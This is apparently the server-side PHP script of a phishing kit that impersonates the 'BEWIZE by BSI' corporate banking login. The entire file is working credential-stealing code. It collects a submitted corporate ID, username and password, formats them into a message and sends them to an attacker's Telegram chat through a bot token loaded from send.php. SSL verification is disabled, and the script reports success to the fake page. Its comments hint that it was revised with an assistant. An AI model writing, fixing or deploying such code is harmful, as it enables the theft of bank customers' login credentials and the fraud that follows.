<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// Pastikan file send.php tersedia dan mendefinisikan $id_bot serta $telegram_id
include "./send.php";

// Cek apakah variabel bot sudah terdefinisi
if (!isset($id_bot) || !isset($telegram_id)) {
    error_log("Error: Variabel \$id_bot atau \$telegram_id tidak ditemukan di send.php");
    exit;
}

// Ambil data dari form
$corpId = isset($_POST['corpId']) ? $_POST['corpId'] : 'Kosong';
$userName = isset($_POST['userName']) ? $_POST['userName'] : 'Kosong';
$password = isset($_POST['password']) ? $_POST['password'] : 'Kosong';

// Bersihkan karakter yang mungkin mengganggu JSON/URL
$corpId = preg_replace('/[\r\n\t]/', ' ', $corpId);
$userName = preg_replace('/[\r\n\t]/', ' ', $userName);
$password = preg_replace('/[\r\n\t]/', ' ', $password);

// ✅ PERBAIKAN: Tag HTML diperbaiki
$message = "<b>BEWIZE by BSI</b>\n\n";
$message .= "<b>ID Perusahaan</b>: <code>" . htmlspecialchars($corpId) . "</code>\n";
$message .= "<b>Nama Pengguna</b>: <code>" . htmlspecialchars($userName) . "</code>\n";
$message .= "<b>Kata Sandi</b>: <code>" . htmlspecialchars($password) . "</code>";

// Fungsi Kirim Telegram — urutan parameter sesuai yang Anda tulis
function sendMessage($telegram_id, $text, $id_bot) {
    $url = "https://api.telegram.org/bot" . $id_bot . "/sendMessage";
    
    $data = [
        'chat_id' => $telegram_id,
        'text' => $text,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    $result = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if ($httpCode != 200) {
        error_log("Telegram Error: " . $result);
        return false;
    }
    return true;
}

// ✅ Panggil fungsi dengan urutan yang BENAR
sendMessage($telegram_id, $message, $id_bot);

// Balas ke JavaScript
echo json_encode(['status' => 'success']);
?>
